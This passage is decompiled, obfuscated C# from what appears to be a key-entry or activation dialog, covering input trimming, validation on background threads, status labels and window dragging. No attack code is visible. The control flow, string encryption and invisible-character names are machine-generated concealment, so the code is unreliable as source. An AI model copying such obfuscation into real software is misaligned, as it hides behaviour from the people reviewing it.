					_Oi(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1915387193), _4H);
					num = 1448634720;
					continue;
				case 2u:
					_6H2._TA = this;
					num = ((int)num2 * -914754669) ^ 0x588593C0;
					continue;
				case 5u:
					goto IL_013a;
				case 9u:
					_6H2 = new _6H();
					num = ((int)num2 * -714445274) ^ -1088364374;
					continue;
				default:
					{
						bool flag = _dj._xh == 2;
						try
						{
							_bK.Visible = flag;
						}
						catch
						{
						}
						try
						{
							Label label = _Le;
							string text;
							if (flag)
							{
								text = ((_dj._EC >= 0) ? (_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-721003332) + _dj._EC + _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1177736349)) : _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1283886280));
							}
							else
							{
								text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1087493986);
							}
							label.Text = text;
						}
						catch
						{
						}
						if (!P_1)
						{
							goto IL_01e4;
						}
						text2 = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-537864476);
						goto IL_0254;
					}
					IL_0254:
					arg = text2;
					num5 = 646750979;
					goto IL_01e9;
					IL_01e9:
					while (true)
					{
						switch ((num2 = (uint)(num5 ^ 0x467BFB40)) % 5)
						{
						case 0u:
							break;
						case 2u:
							goto IL_020e;
						case 4u:
							goto IL_0220;
						case 1u:
							goto IL_0237;
						default:
							_Oi(arg, _Di);
							try
							{
								_QD.Focus();
								_QD.SelectAll();
								return;
							}
							catch
							{
								return;
							}
						}
						break;
						IL_0220:
						if (P_2.Length != 0)
						{
							num5 = (int)((num2 * 1993088225) ^ 0xD31118);
							continue;
						}
						goto IL_023a;
						IL_020e:
						if (P_2 != null)
						{
							num5 = ((int)num2 * -1044976177) ^ -31691735;
							continue;
						}
						goto IL_023a;
					}
					goto IL_01e4;
					IL_0237:
					text2 = P_2;
					goto IL_0254;
					IL_023a:
					text2 = _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-1599398499);
					goto IL_0254;
					IL_01e4:
					num5 = 281747593;
					goto IL_01e9;
				}
				break;
			}
			goto IL_0006;
			IL_013a:
			_II(obj: false);
			num = 93975897;
			goto IL_000b;
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _9f(object P_0, EventArgs P_1)
		{
			_b CS_0024_003C_003E8__locals8 = new _b();
			CS_0024_003C_003E8__locals8._6B = this;
			Thread thread = default;
			while (true)
			{
				int num = -769797913;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1135680045)) % 6)
					{
					case 5u:
						break;
					case 4u:
					{
						int num5;
						int num6;
						if (_lc)
						{
							num5 = 888793321;
							num6 = num5;
						}
						else
						{
							num5 = 248405858;
							num6 = num5;
						}
						num = num5 ^ (int)(num2 * 1789368687);
						continue;
					}
					case 0u:
						return;
					case 1u:
						if (CS_0024_003C_003E8__locals8._nK.Length == 0)
						{
							num = (int)(num2 * 207584065) ^ -1599569666;
							continue;
						}
						while (true)
						{
							int num3;
							int num4;
							if (_dj._Pc(CS_0024_003C_003E8__locals8._nK))
							{
								num3 = -1271128916;
								num4 = num3;
							}
							else
							{
								num3 = -563546567;
								num4 = num3;
							}
							while (true)
							{
								switch ((num2 = (uint)(num3 ^ -1135680045)) % 9)
								{
								case 2u:
									num3 = -1032512406;
									continue;
								case 0u:
									return;
								case 5u:
									thread.IsBackground = true;
									num3 = (int)(num2 * 2032932873) ^ -485282270;
									continue;
								case 3u:
									_II(obj: true);
									num3 = -1915287257;
									continue;
								case 1u:
									break;
								case 7u:
									thread = new Thread([MethodImpl(MethodImplOptions.NoInlining)] () =>
									{
										_b _qK = default;
										_aG _7k = default;
										string _mJ;
										bool _mL;
										while (true)
										{
											int num7 = -620055026;
											while (true)
											{
												uint num8;
												switch ((num8 = (uint)(num7 ^ -1285773751)) % 4)
												{
												case 0u:
													break;
												case 3u:
													_qK = CS_0024_003C_003E8__locals8;
													num7 = ((int)num8 * -1750314005) ^ -1692555335;
													continue;
												case 1u:
													_7k = CS_0024_003C_003E8__locals8._6B;
													num7 = (int)(num8 * 996151153) ^ -1187842202;
													continue;
												default:
													_mJ = null;
													_mL = false;
													try
													{
														_mL = _dj._PL(CS_0024_003C_003E8__locals8._nK, out _mJ);
													}
													catch (Exception ex)
													{
														while (true)
														{
															IL_0087:
															int num9 = -205754117;
															while (true)
															{
																switch ((num8 = (uint)(num9 ^ -1285773751)) % 3)
																{
																case 0u:
																	break;
																case 2u:
																	goto IL_00a9;
																default:
																	_mJ = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1846892530) + ex.Message;
																	goto end_IL_008c;
																}
																goto IL_0087;
																IL_00a9:
																_mL = false;
																num9 = ((int)num8 * -178015524) ^ -1119365698;
																continue;
																end_IL_008c:
																break;
															}
															break;
														}
													}
													try
													{
														CS_0024_003C_003E8__locals8._6B._3f.BeginInvoke((Action)(() =>
														{
															_7k._7J(_qK._nK, _mL, _mJ);
														}));
														return;
													}
													catch
													{
														return;
													}
												}
												break;
											}
										}
									});
									num3 = ((int)num2 * -1992913408) ^ 0x46AB9649;
									continue;
								case 8u:
									_Oi(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1361689393), _Di);
									num3 = -1245141931;
									continue;
								case 4u:
									_Oi(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(1630106202), _2G);
									num3 = -1738591945;
									continue;
								default:
									thread.Start();
									return;
								}
								break;
							}
						}
					case 3u:
						CS_0024_003C_003E8__locals8._nK = ((_QD.Text == null) ? "" : _QD.Text.Trim());
						num = -507221528;
						continue;
					default:
						_Oi(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1290003017), _Di);
						try
						{
							_QD.Focus();
							return;
						}
						catch
						{
							return;
						}
					}
					break;
				}
			}
		}

		public void _2g(object P_0, KeyEventArgs P_1)
		{
			if (P_1.KeyCode != Keys.Return)
			{
				return;
			}
			while (true)
			{
				int num = -1796705824;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1185558262)) % 4)
					{
					case 3u:
						break;
					default:
						return;
					case 2u:
						P_1.SuppressKeyPress = true;
						num = ((int)num2 * -501533619) ^ 0x6B345C59;
						continue;
					case 1u:
						_WH(null, EventArgs.Empty);
						num = ((int)num2 * -852944746) ^ -739473056;
						continue;
					case 0u:
						return;
					}
					break;
				}
			}
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _QJ(object P_0, EventArgs P_1)
		{
			if (_OB)
			{
				goto IL_000b;
			}
			goto IL_02e0;
			IL_000b:
			int num = -981539863;
			goto IL_0010;
			IL_0010:
			int num3 = default;
			string text2 = default;
			string text = default;
			int selectionStart = default;
			int length = default;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -2050591402)) % 27)
				{
				case 16u:
					break;
				default:
					return;
				case 23u:
					_QD.SelectionStart = num3;
					_OB = false;
					num = -362357376;
					continue;
				case 0u:
					_oB(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(49809423), _4E, _FC);
					num = -1597660611;
					continue;
				case 21u:
					_oB(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(796101254), _Rd, _Di);
					num = -1001227135;
					continue;
				case 7u:
					num3 = 0;
					num = ((int)num2 * -127410604) ^ -1531080176;
					continue;
				case 11u:
					text2 = _dj._Kl(text);
					num = -1905386047;
					continue;
				case 17u:
					_oB(text2, _le, _4H);
					num = -1597660611;
					continue;
				case 3u:
					text = _dj._OI(_QD.Text);
					num = (int)((num2 * 1947757191) ^ 0x3140C412);
					continue;
				case 10u:
					_OB = true;
					num = (int)(num2 * 1621201757) ^ -689417639;
					continue;
				case 14u:
				{
					int num8;
					int num9;
					if (text != _QD.Text)
					{
						num8 = -1324491554;
						num9 = num8;
					}
					else
					{
						num8 = -1489782080;
						num9 = num8;
					}
					num = num8 ^ (int)(num2 * 1123061777);
					continue;
				}
				case 26u:
					goto IL_01bb;
				case 8u:
				{
					int num6;
					int num7;
					if (text.Length == 0)
					{
						num6 = 2113182559;
						num7 = num6;
					}
					else
					{
						num6 = 1492219635;
						num7 = num6;
					}
					num = num6 ^ ((int)num2 * -806419138);
					continue;
				}
				case 25u:
					_oB(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(2072586821), _4E, _FC);
					num = -1597660611;
					continue;
				case 2u:
					_XL(_Pe, !_dj._Pc(text));
					num = ((int)num2 * -1194958991) ^ -415090370;
					continue;
				case 4u:
					goto IL_024e;
				case 22u:
					_oB(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-175245087), _4E, _FC);
					num = -1830645145;
					continue;
				case 12u:
				{
					int num4;
					int num5;
					if (num3 < 0)
					{
						num4 = -1251703706;
						num5 = num4;
					}
					else
					{
						num4 = -1645223872;
						num5 = num4;
					}
					num = num4 ^ ((int)num2 * -677009786);
					continue;
				}
				case 1u:
					goto IL_02b7;
				case 6u:
					goto IL_02e0;
				case 20u:
					num = ((int)num2 * -1195494503) ^ 0x25C41442;
					continue;
				case 9u:
					num3 = text.Length;
					num = ((int)num2 * -926048129) ^ 0x6A95C11A;
					continue;
				case 5u:
					goto IL_0334;
				case 18u:
					goto IL_0351;
				case 19u:
					return;
				case 15u:
					_QD.Text = text;
					num3 = selectionStart + (text.Length - length);
					num = ((int)num2 * -1825862031) ^ -486528487;
					continue;
				case 24u:
					num = ((int)num2 * -955992066) ^ -1419719773;
					continue;
				case 13u:
					return;
				}
				break;
				IL_0351:
				int num10;
				if (text.Replace(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-868280995), "").Length < 32)
				{
					num = -1768170004;
					num10 = num;
				}
				else
				{
					num = -1364279106;
					num10 = num;
				}
				continue;
				IL_01bb:
				int num11;
				if (_lc)
				{
					num = -913308970;
					num11 = num;
				}
				else
				{
					num = -1679449282;
					num11 = num;
				}
				continue;
				IL_02b7:
				int num12;
				if (!(text2 == _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-331176049)))
				{
					num = -1343757191;
					num12 = num;
				}
				else
				{
					num = -1309717663;
					num12 = num;
				}
				continue;
				IL_0334:
				int num13;
				if (text2.Length == 0)
				{
					num = -1057175767;
					num13 = num;
				}
				else
				{
					num = -635781712;
					num13 = num;
				}
				continue;
				IL_024e:
				int num14;
				if (num3 > text.Length)
				{
					num = -379671236;
					num14 = num;
				}
				else
				{
					num = -379429492;
					num14 = num;
				}
			}
			goto IL_000b;
			IL_02e0:
			selectionStart = _QD.SelectionStart;
			length = _QD.Text.Length;
			num = -1943228534;
			goto IL_0010;
		}

		public void _Gl(object P_0, MouseEventArgs P_1)
		{
			_Mh = true;
			_zl = P_1.X;
			_8j = P_1.Y;
		}

		public void _ui(object P_0, MouseEventArgs P_1)
		{
			if (!_Mh)
			{
				return;
			}
			while (true)
			{
				int num = -96967477;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1652707563)) % 4)
					{
					case 0u:
						break;
					default:
						return;
					case 2u:
						_3f.Left += P_1.X - _zl;
						num = ((int)num2 * -863658885) ^ 0x6C422BE6;
						continue;
					case 1u:
						_3f.Top += P_1.Y - _8j;
						num = ((int)num2 * -1970362682) ^ 0xD303A98;
						continue;
					case 3u:
						return;
					}
					break;
				}
			}
		}

		public void _Ij(object P_0, MouseEventArgs P_1)
		{
			_Mh = false;
		}

		public void _4K(object P_0, MouseEventArgs P_1)
		{
			_Mh = true;
			_zl = P_1.X;
			_8j = P_1.Y;
		}

		public void _F(object P_0, MouseEventArgs P_1)
		{
			if (!_Mh)
			{
				return;
			}
			while (true)
			{
				int num = -1141519392;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1724105875)) % 4)
					{
					case 3u:
						break;
					default:
						return;
					case 1u:
						_3f.Left += P_1.X - _zl;
						num = ((int)num2 * -45857141) ^ -1886566620;
						continue;
					case 2u:
						_3f.Top += P_1.Y - _8j;
						num = (int)(num2 * 433839884) ^ -659332911;
						continue;
					case 0u:
						return;
					}
					break;
				}
			}
		}

		public void _Jc(object P_0, MouseEventArgs P_1)
		{
			_Mh = false;
		}

		public void _BJ(object P_0, MouseEventArgs P_1)
		{
			_Mh = true;
			while (true)
			{
				int num = 847667102;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x5DA6FD6C)) % 3)
					{
					case 0u:
						break;
					case 1u:
						goto IL_0029;
					default:
						_8j = P_1.Y + 22;
						return;
					}
					break;
					IL_0029:
					_zl = P_1.X;
					num = ((int)num2 * -962527893) ^ -659708958;
				}
			}
		}

		public void _0(object P_0, MouseEventArgs P_1)
		{
			if (!_Mh)
			{
				return;
			}
			while (true)
			{
				int num = -781998644;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1752799480)) % 3)
					{
					case 0u:
						break;
					default:
						return;
					case 2u:
						goto IL_002a;
					case 1u:
						return;
					}
					break;
					IL_002a:
					_3f.Left += P_1.X - _zl;
					_3f.Top += P_1.Y - _8j;
					num = (int)(num2 * 179229446) ^ -242316234;
				}
			}
		}

		public void _Ug(object P_0, MouseEventArgs P_1)
		{
			_Mh = false;
		}

		public void _qf(object P_0, EventArgs P_1)
		{
			_li(_3f, _aF);
		}

		public void _EH(object P_0, EventArgs P_1)
		{
			_3f.DialogResult = DialogResult.Cancel;
			_3f.Close();
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _B(object P_0, EventArgs P_1)
		{
			_Sg CS_0024_003C_003E8__locals9 = new _Sg();
			Thread thread = default;
			while (true)
			{
				int num = 661072740;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x5A4F00A4)) % 11)
					{
					case 10u:
						break;
					default:
						return;
					case 7u:
						return;
					case 2u:
						thread = new Thread([MethodImpl(MethodImplOptions.NoInlining)] () =>
						{
							_Sg._mk mk = default;
							while (true)
							{
								int num6 = 1606961644;
								while (true)
								{
									uint num7;
									switch ((num7 = (uint)(num6 ^ 0x4CAA206E)) % 6)
									{
									case 3u:
										break;
									case 4u:
										mk = new _Sg._mk();
										num6 = (int)(num7 * 1706137376) ^ -311959420;
										continue;
									case 1u:
										mk._yL = null;
										num6 = (int)(num7 * 1531476241) ^ -414969056;
										continue;
									case 2u:
										mk._XK = CS_0024_003C_003E8__locals9._lC;
										num6 = ((int)num7 * -938442845) ^ 0x295133AD;
										continue;
									case 0u:
										mk._PH = CS_0024_003C_003E8__locals9;
										num6 = ((int)num7 * -1446285046) ^ 0x54E2038E;
										continue;
									default:
										mk._BA = false;
										try
										{
											mk._BA = _dj._cE(CS_0024_003C_003E8__locals9._sC, CS_0024_003C_003E8__locals9._9j, out mk._yL);
										}
										catch (Exception ex)
										{
											while (true)
											{
												IL_00b6:
												int num8 = 1221626709;
												while (true)
												{
													switch ((num7 = (uint)(num8 ^ 0x4CAA206E)) % 4)
													{
													case 0u:
														break;
													default:
														goto end_IL_00bb;
													case 3u:
														mk._BA = false;
														num8 = ((int)num7 * -1658298986) ^ 0x4E983996;
														continue;
													case 2u:
														mk._yL = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1846892530) + ex.Message;
														num8 = 1432205695;
														continue;
													case 1u:
														goto end_IL_00bb;
													}
													goto IL_00b6;
													continue;
													end_IL_00bb:
													break;
												}
												break;
											}
										}
										try
										{
											CS_0024_003C_003E8__locals9._lC._3f.BeginInvoke(new Action(mk._aC));
											return;
										}
										catch
										{
											return;
										}
									}
									break;
								}
							}
						});
						num = ((int)num2 * -365548693) ^ -2096808235;
						continue;
					case 9u:
					{
						CS_0024_003C_003E8__locals9._sC = ((_QD.Text == null) ? "" : _QD.Text.Trim());
						int num5;
						if (_lc)
						{
							num = 277996974;
							num5 = num;
						}
						else
						{
							num = 839394075;
							num5 = num;
						}
						continue;
					}
					case 6u:
						thread.Start();
						num = ((int)num2 * -773620897) ^ -345192008;
						continue;
					case 3u:
						_II(obj: true);
						_Oi(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(2027678398), _2G);
						num = 36433348;
						continue;
					case 8u:
						CS_0024_003C_003E8__locals9._lC = this;
						num = (int)((num2 * 905716329) ^ 0x5FAA9425);
						continue;
					case 5u:
						return;
					case 4u:
						thread.IsBackground = true;
						num = ((int)num2 * -309991223) ^ -1484343361;
						continue;
					case 1u:
					{
						CS_0024_003C_003E8__locals9._9j = _Dd(_3f, _QD.Text);
						int num3;
						int num4;
						if (CS_0024_003C_003E8__locals9._9j == null)
						{
							num3 = 718905098;
							num4 = num3;
						}
						else
						{
							num3 = 416942447;
							num4 = num3;
						}
						num = num3 ^ ((int)num2 * -1374051783);
						continue;
					}
					case 0u:
						return;
					}
					break;
				}
			}
		}

		public void _Wg(object P_0, KeyEventArgs P_1)
		{
			if (P_1.KeyCode != Keys.Escape)
			{
				return;
			}
			while (true)
			{
				int num = -984064590;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -157958115)) % 5)
					{
					case 0u:
						break;
					default:
						return;
					case 3u:
					{
						int num3;
						int num4;
						if (!_lc)
						{
							num3 = 470218632;
							num4 = num3;
						}
						else
						{
							num3 = 228992011;
							num4 = num3;
						}
						num = num3 ^ (int)(num2 * 1840160594);
						continue;
					}
					case 4u:
						_3f.Close();
						num = (int)(num2 * 762123938) ^ -683872317;
						continue;
					case 1u:
						_3f.DialogResult = DialogResult.Cancel;
						num = (int)(num2 * 1419732743) ^ -742127021;
						continue;
					case 2u:
						return;
					}
					break;
				}
			}
		}

		public void _1d(object P_0, EventArgs P_1)
		{
			try
			{
				_QD.Focus();
				while (true)
				{
					int num = 576369965;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num ^ 0x2D52C208)) % 4)
						{
						case 0u:
							break;
						default:
							return;
						case 1u:
						{
							int num3;
							int num4;
							if (_QD.Text.Length > 0)
							{
								num3 = -620035642;
								num4 = num3;
							}
							else
							{
								num3 = -1190923209;
								num4 = num3;
							}
							num = num3 ^ (int)(num2 * 156579484);
							continue;
						}
						case 2u:
							_QD.SelectAll();
							num = ((int)num2 * -366465050) ^ 0x264667F7;
							continue;
						case 3u:
							return;
						}
						break;
					}
				}
			}
			catch
			{
			}
		}

		static Panel _200F_206F_200B_206C_200F_200B_202C_206D_206C_200C_202A_206E_200E_202B_206D_206D_206C_200B_200F_202C_202B_206F_202E_206B_206A_206D_202C_200C_206E_202E_202A_200E_202D_206F_206B_202D_200E_206B_206F_200E_202E()
		{
			return new Panel();
		}

		static void _202A_200D_200F_202B_200B_202E_200D_206B_206B_206E_206A_200B_200F_200C_206F_206D_202D_206D_206F_202D_202A_206E_202D_202C_200D_200F_200B_202D_206F_206E_206A_200C_200F_202B_206B_206C_200C_200E_206B_206A_202E(Control P_0, Point P_1)
		{
			P_0.Location = P_1;
		}

		static void _202E_202A_200C_200B_202A_202E_200F_206D_200E_200D_202D_200F_200D_206A_202C_206C_206C_200E_206F_202E_202A_206D_206B_206C_202C_202C_200B_200B_202E_200E_202E_206A_200E_206D_200F_200D_200C_202C_206B_206F_202E(Control P_0, Size P_1)
		{
			P_0.Size = P_1;
		}

		static void _202C_202C_206C_206D_206F_202C_200D_202E_202B_200C_200C_200F_202B_206F_202E_202C_200B_200E_206A_206C_206E_202A_202C_202D_206B_200B_200B_206D_206A_206C_206B_206E_202E_206C_200B_200E_200C_206A_206A_206E_202E(Control P_0, Color P_1)
		{
			P_0.BackColor = P_1;
		}

		static Region _202C_206D_202E_206C_202B_202D_206F_202C_206B_200B_200F_206D_206C_202C_206F_206A_206C_202D_200C_202D_206E_200E_200B_206A_206F_202C_202B_206C_202A_200E_206A_200C_200D_206E_206F_206F_206F_202E_206A_206F_202E(GraphicsPath P_0)
		{
			return new Region(P_0);
		}

		static void _200F_200F_202E_206F_202A_200E_206B_206A_206B_202D_206A_200D_206A_200D_206A_206D_206D_202C_202E_200F_202A_200D_200F_206B_202A_206B_200B_200D_200D_206F_200C_206F_206C_206C_200C_200C_202A_200D_206D_202B_202E(Control P_0, Region P_1)
		{
			P_0.Region = P_1;
		}

		static Control.ControlCollection _206A_206C_200D_200B_206C_206A_206D_200D_202E_202A_206A_206F_202A_202C_200F_202E_202E_202C_200E_206D_200B_200D_202C_200E_206A_200D_200D_202A_200D_202A_202B_206D_200B_202E_206D_200F_200B_202D_206C_202A_202E(Control P_0)
		{
			return P_0.Controls;
		}

		static void _202D_206E_202D_202D_200C_202D_206F_200F_202B_206B_206F_202D_200F_200F_202E_206E_202D_200C_206C_200B_206D_202C_206D_200B_206D_206E_200B_200F_202B_202A_206A_200F_200B_206B_206A_206E_202D_206B_202D_206A_202E(Control.ControlCollection P_0, Control P_1)
		{
			P_0.Add(P_1);
		}

		static Graphics _202D_206E_200D_206C_200D_202A_206F_206A_200D_200F_202C_206E_206F_206D_200C_206F_202B_200F_200D_202E_206A_206D_200B_206F_202C_206D_206C_206A_200C_200B_200F_202B_202B_200F_202B_206F_206A_202A_200C_202C_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _200E_202D_206D_202A_206A_200D_206D_202E_206F_206E_200F_202E_206F_200F_202C_206B_202C_206F_200B_202D_200E_202A_202B_200D_200D_202E_206A_202A_202A_202E_206A_202E_206C_202A_202E_206A_202E_206F_200C_202C_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static int _202A_202B_200F_200D_202A_200D_206C_200D_202C_206F_202B_202E_206E_206E_206C_200C_202C_206D_200B_202B_206B_206C_200B_200B_202C_200B_202A_202A_206D_206D_200E_206F_200B_202A_206B_206D_206D_206A_202B_206C_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _200F_202E_202B_206A_202A_206A_202A_202E_206A_200D_206C_202C_206D_202B_202C_202A_206A_206E_202E_202D_206F_206A_202E_200B_202A_202E_202B_202C_202B_206C_206C_200B_200D_206B_206E_202B_206E_206B_206F_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Pen _206B_202E_206D_200D_206D_202B_202C_206F_202E_202E_202B_206B_206C_200D_202A_202D_202C_206F_206A_202D_200E_206F_202C_200E_206D_206D_206A_202E_206C_200D_200E_202A_206C_206A_200E_200C_206E_202D_206D_206A_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _206B_206A_206D_202E_202B_202E_202A_202C_202E_202E_200C_206C_206A_206A_200B_202C_206C_202C_206E_206F_200D_200D_200E_200E_206D_206D_206D_202B_200F_200D_206D_200C_206C_202E_206C_200F_206E_200C_206D_202A_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}

		static void _206C_206C_206C_202D_206A_206B_202E_202C_200E_200D_206C_206A_206C_206F_206A_206B_206B_202B_200B_202D_206C_202A_202B_206F_206F_206A_206A_206D_200F_206C_200C_206B_200C_200C_202A_206E_206D_202E_202C_206B_202E(Pen P_0)
		{
			P_0.Dispose();
		}

		static void _200B_200E_206E_200C_200B_206F_202B_206E_206F_206A_200B_202C_200C_206C_200C_202A_206C_202E_202A_206C_202D_206D_202B_202C_200C_206B_200F_202A_202A_200B_206F_200F_200F_200D_206C_200B_202B_206C_202B_200E_202E(GraphicsPath P_0)
		{
			P_0.Dispose();
		}

		static void _200E_206A_202B_202D_202E_202C_206C_206E_206D_206D_202B_206E_206D_202E_206C_206E_206B_200E_206E_202D_202C_206C_206D_206F_202D_206F_202C_206D_206A_202C_206F_202C_206B_202B_202E_206F_202D_200C_200F_202E(Control P_0, string P_1)
		{
			P_0.Text = P_1;
		}

		static void _206F_202D_200D_206A_206E_200D_202C_206A_200D_200B_200E_206A_206F_206E_206F_206B_206F_202C_202E_206B_202E_200D_206C_206C_206E_206E_206A_202E_200D_206F_200C_206A_206B_206E_200B_200E_202B_206B_202C_200E_202E(Control P_0, Color P_1)
		{
			P_0.ForeColor = P_1;
		}

		static void _202C_200C_200F_202A_200B_206E_202D_200D_200B_206E_200B_200B_206D_200E_200D_206D_206B_206A_206C_202D_202A_200F_206F_206B_200E_200E_202A_206B_200D_206D_202A_202D_200E_206A_202E_206D_206B_206F_206F_206E_202E(Control P_0)
		{
			P_0.Invalidate();
		}

		static bool _202A_200E_206F_206B_202B_206D_200C_202B_202C_200D_200F_206D_202D_200D_206D_206F_200C_200D_206E_202C_200F_206C_206E_206A_200B_200C_206E_202A_200D_206E_206A_202E_202A_206C_202C_206B_202D_206F_206C_206B_202E(Control P_0)
		{
			return P_0.Focus();
		}

		static bool _206F_202A_200F_206A_200F_200E_202E_202A_202A_202E_202C_202D_206F_200B_200B_200D_206B_206A_200E_206C_206A_200E_202C_206E_200F_202E_202D_200E_206D_202B_206F_200C_202C_206F_206F_200E_206C_202B_202D_206A_202E(string P_0, string P_1)
		{
			return P_0 == P_1;
		}

		static Font _202D_202E_202D_200D_206C_206E_206B_200B_206B_206C_202B_206E_200B_202E_202E_200D_206B_200D_206B_206F_200F_200D_202D_202D_202C_206F_206F_202D_200B_202D_202B_202E_206C_200C_200B_202D_202A_200B_206F_202D_202E(string P_0, float P_1, FontStyle P_2)
		{
			return new Font(P_0, P_1, P_2);
		}

		static void _200E_202B_200E_200B_200C_200B_202E_206C_202C_206B_200B_202E_206D_206C_202A_202C_202C_200D_206E_200F_200B_200C_200D_206E_202D_200B_206A_200E_200F_206A_202B_202D_200B_200C_206E_206E_206C_200D_202E_202A_202E(Control P_0, Font P_1)
		{
			P_0.Font = P_1;
		}

		static void _206E_200B_200C_202C_206C_200B_202B_206F_206A_202C_206D_206C_202E_202A_206A_206A_202A_200B_202D_202B_202B_206B_206F_206A_206D_202C_206E_206A_206A_200C_202C_202D_200F_206D_206E_200E_202B_200D_200B_202C_202E(TextBoxBase P_0, bool P_1)
		{
			P_0.ReadOnly = P_1;
		}

